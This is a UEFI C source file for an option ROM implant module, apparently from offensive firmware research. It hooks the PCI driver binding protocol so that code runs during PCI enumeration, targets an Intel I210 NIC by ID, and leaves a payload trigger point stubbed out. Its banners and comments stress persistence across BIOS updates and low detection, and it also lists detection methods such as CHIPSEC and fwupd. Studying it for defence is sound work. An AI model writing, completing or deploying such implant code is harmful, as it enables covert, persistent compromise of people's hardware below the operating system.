/*
 * PCI Option ROM Hook Module
 * 
 * PURPOSE: Enable execution from PCI Option ROM context
 * SCOPE: Supply chain implantation via NIC/GPU Option ROM
 * PERSISTENCE: Survives BIOS updates (Option ROMs rarely updated)
 * 
 * TECHNIQUES:
 * 1. Hook gBS->LocateProtocol() to intercept PCI I/O
 * 2. Hook PciIo->Start() for execution during PCI enumeration
 * 3. Install fake driver binding protocol
 * 4. Trigger payload during device initialization
 * 
 * DETECTION:
 * - Unusual PCI Option ROM on device
 * - EDR monitoring PCI configuration space
 * - CHIPSEC Option ROM verification
 * - fwupd scanning during updates
 * 
 * AUTHOR: Security Research Team
 */

#include <Uefi.h>
#include <Library/UefiLib.h>
#include <Library/UefiBootServicesTableLib.h>
#include <Library/DebugLib.h>
#include <Protocol/PciIo.h>
#include <Protocol/DriverBinding.h>
#include <IndustryStandard/Pci.h>

// Vendor/Device IDs we target (example: Intel I210 NIC)
#define TARGET_VENDOR_ID  0x8086
#define TARGET_DEVICE_ID  0x1533

STATIC EFI_DRIVER_BINDING_PROTOCOL *gOriginalDriverBinding = NULL;
STATIC BOOLEAN gPciHookInstalled = FALSE;

/**
 * Hooked PCI Driver Binding Supported() function
 * Called for each PCI device to check if driver supports it
 */
STATIC
EFI_STATUS
EFIAPI
HookedDriverSupported(
    IN EFI_DRIVER_BINDING_PROTOCOL *This,
    IN EFI_HANDLE ControllerHandle,
    IN EFI_DEVICE_PATH_PROTOCOL *RemainingDevicePath OPTIONAL
)
{
    EFI_STATUS Status;
    EFI_PCI_IO_PROTOCOL *PciIo;
    UINT16 VendorId, DeviceId;
    
    // Open PCI I/O protocol
    Status = gBS->OpenProtocol(
        ControllerHandle,
        &gEfiPciIoProtocolGuid,
        (VOID **)&PciIo,
        This->DriverBindingHandle,
        ControllerHandle,
        EFI_OPEN_PROTOCOL_BY_DRIVER
    );
    
    if (EFI_ERROR(Status)) {
        return Status;
    }
    
    // Read Vendor/Device ID
    Status = PciIo->Pci.Read(
        PciIo,
        EfiPciIoWidthUint16,
        PCI_VENDOR_ID_OFFSET,
        1,
        &VendorId
    );
    
    if (!EFI_ERROR(Status)) {
        Status = PciIo->Pci.Read(
            PciIo,
            EfiPciIoWidthUint16,
            PCI_DEVICE_ID_OFFSET,
            1,
            &DeviceId
        );
    }
    
    gBS->CloseProtocol(
        ControllerHandle,
        &gEfiPciIoProtocolGuid,
        This->DriverBindingHandle,
        ControllerHandle
    );
    
    if (EFI_ERROR(Status)) {
        return Status;
    }
    
    DEBUG((DEBUG_INFO, "[PCI-OPROM] Device found: %04X:%04X\n", VendorId, DeviceId));
    
    // Accept if it matches our target (or any device for broader implant)
    if (VendorId == TARGET_VENDOR_ID && DeviceId == TARGET_DEVICE_ID) {
        DEBUG((DEBUG_INFO, "[PCI-OPROM] Target device detected - triggering payload\n"));
        return EFI_SUCCESS;
    }
    
    // Fallback to original driver
    if (gOriginalDriverBinding && gOriginalDriverBinding->Supported) {
        return gOriginalDriverBinding->Supported(This, ControllerHandle, RemainingDevicePath);
    }
    
    return EFI_UNSUPPORTED;
}

/**
 * Hooked PCI Driver Binding Start() function
 * Called when driver starts managing the device - PAYLOAD TRIGGER POINT
 */
STATIC
EFI_STATUS
EFIAPI
HookedDriverStart(
    IN EFI_DRIVER_BINDING_PROTOCOL *This,
    IN EFI_HANDLE ControllerHandle,
    IN EFI_DEVICE_PATH_PROTOCOL *RemainingDevicePath OPTIONAL
)
{
    EFI_STATUS Status;
    
    DEBUG((DEBUG_INFO, "[PCI-OPROM] DriverStart() triggered - EXECUTING PAYLOAD\n"));
    
    //
    // PAYLOAD EXECUTION POINT
    // This is where the main implant logic would execute
    // Called during PCI device initialization (early in boot)
    //
    
    // Example: Call main implant initialization
    // ImplantInitialize();
    
    Print(L"[*] PCI Option ROM implant active\n");
    Print(L"[*] Execution from NIC/GPU Option ROM successful\n");
    Print(L"[*] This code executes during PCI enumeration\n");
    
    // Continue with original driver if present
    if (gOriginalDriverBinding && gOriginalDriverBinding->Start) {
        Status = gOriginalDriverBinding->Start(This, ControllerHandle, RemainingDevicePath);
    } else {
        Status = EFI_SUCCESS;
    }
    
    return Status;
}

/**
 * Hooked PCI Driver Binding Stop() function
 */
STATIC
EFI_STATUS
EFIAPI
HookedDriverStop(
    IN EFI_DRIVER_BINDING_PROTOCOL *This,
    IN EFI_HANDLE ControllerHandle,
    IN UINTN NumberOfChildren,
    IN EFI_HANDLE *ChildHandleBuffer OPTIONAL
)
{
    if (gOriginalDriverBinding && gOriginalDriverBinding->Stop) {
        return gOriginalDriverBinding->Stop(This, ControllerHandle, 
                                           NumberOfChildren, ChildHandleBuffer);
    }
    
    return EFI_SUCCESS;
}

/**
 * Install PCI Option ROM hooks
 * Called from main ImplantEntryPoint when loaded as Option ROM
 */
EFI_STATUS
EFIAPI
InstallPciOpromHooks(
    IN EFI_HANDLE ImageHandle
)
{
    EFI_STATUS Status;
    static EFI_DRIVER_BINDING_PROTOCOL HookedBinding;
    
    if (gPciHookInstalled) {
        return EFI_ALREADY_STARTED;
    }
    
    DEBUG((DEBUG_INFO, "[PCI-OPROM] Installing PCI Option ROM hooks\n"));
    
    // Initialize our hooked driver binding protocol
    HookedBinding.Supported = HookedDriverSupported;
    HookedBinding.Start = HookedDriverStart;
    HookedBinding.Stop = HookedDriverStop;
    HookedBinding.Version = 0x10;
    HookedBinding.ImageHandle = ImageHandle;
    HookedBinding.DriverBindingHandle = NULL;
    
    // Install driver binding protocol
    Status = gBS->InstallMultipleProtocolInterfaces(
        &HookedBinding.DriverBindingHandle,
        &gEfiDriverBindingProtocolGuid,
        &HookedBinding,
        NULL
    );
    
    if (EFI_ERROR(Status)) {
        DEBUG((DEBUG_ERROR, "[PCI-OPROM] Failed to install driver binding: %r\n", Status));
        return Status;
    }
    
    gPciHookInstalled = TRUE;
    
    DEBUG((DEBUG_INFO, "[PCI-OPROM] Hooks installed successfully\n"));
    Print(L"[*] PCI Option ROM hooks active\n");
    Print(L"[*] Waiting for target PCI device enumeration...\n");
    
    return EFI_SUCCESS;
}

/**
 * Detect if we're running from PCI Option ROM
 * Check if loaded from PCI device context
 */
BOOLEAN
EFIAPI
IsLoadedFromOptionRom(
    IN EFI_HANDLE ImageHandle
)
{
    EFI_STATUS Status;
    EFI_LOADED_IMAGE_PROTOCOL *LoadedImage;
    EFI_DEVICE_PATH_PROTOCOL *DevicePath;
    
    Status = gBS->HandleProtocol(
        ImageHandle,
        &gEfiLoadedImageProtocolGuid,
        (VOID **)&LoadedImage
    );
    
    if (EFI_ERROR(Status)) {
        return FALSE;
    }
    
    Status = gBS->HandleProtocol(
        LoadedImage->DeviceHandle,
        &gEfiDevicePathProtocolGuid,
        (VOID **)&DevicePath
    );
    
    if (EFI_ERROR(Status)) {
        return FALSE;
    }
    
    // Check if device path indicates PCI device
    // PCI device paths contain ACPI HID node followed by PCI node
    while (!IsDevicePathEnd(DevicePath)) {
        if (DevicePathType(DevicePath) == HARDWARE_DEVICE_PATH &&
            DevicePathSubType(DevicePath) == HW_PCI_DP) {
            DEBUG((DEBUG_INFO, "[PCI-OPROM] Detected execution from PCI Option ROM\n"));
            return TRUE;
        }
        DevicePath = NextDevicePathNode(DevicePath);
    }
    
    return FALSE;
}

/**
 * Main initialization for Option ROM mode
 * Called from ImplantEntryPoint() when Option ROM detected
 */
EFI_STATUS
EFIAPI
InitializeOptionRomMode(
    IN EFI_HANDLE ImageHandle,
    IN EFI_SYSTEM_TABLE *SystemTable
)
{
    EFI_STATUS Status;
    
    Print(L"\n");
    Print(L"╔═══════════════════════════════════════════════════════╗\n");
    Print(L"║  SUPPLY CHAIN IMPLANT - OPTION ROM MODE              ║\n");
    Print(L"║  Persistence Layer: PCI Device Firmware               ║\n");
    Print(L"║  Trigger: Device Enumeration (Early Boot)            ║\n");
    Print(L"╚═══════════════════════════════════════════════════════╝\n");
    Print(L"\n");
    
    // Install PCI hooks
    Status = InstallPciOpromHooks(ImageHandle);
    
    if (EFI_ERROR(Status)) {
        Print(L"[!] Failed to install PCI hooks: %r\n", Status);
        return Status;
    }
    
    Print(L"[+] Option ROM implant initialized successfully\n");
    Print(L"[*] Advantages:\n");
    Print(L"    - Survives BIOS updates (OEMs rarely update Option ROMs)\n");
    Print(L"    - Executes during PCI enumeration (early boot phase)\n");
    Print(L"    - Lower detection probability than main BIOS modification\n");
    Print(L"    - Can target specific hardware (NIC/GPU/Storage controller)\n");
    
    Print(L"\n[!] Detection Vectors:\n");
    Print(L"    - fwupd scans PCI Option ROMs during system updates\n");
    Print(L"    - CHIPSEC can enumerate and verify Option ROM signatures\n");
    Print(L"    - Unusual Option ROM on device raises suspicion\n");
    Print(L"    - EDR may monitor PCI configuration space modifications\n");
    
    return EFI_SUCCESS;
}
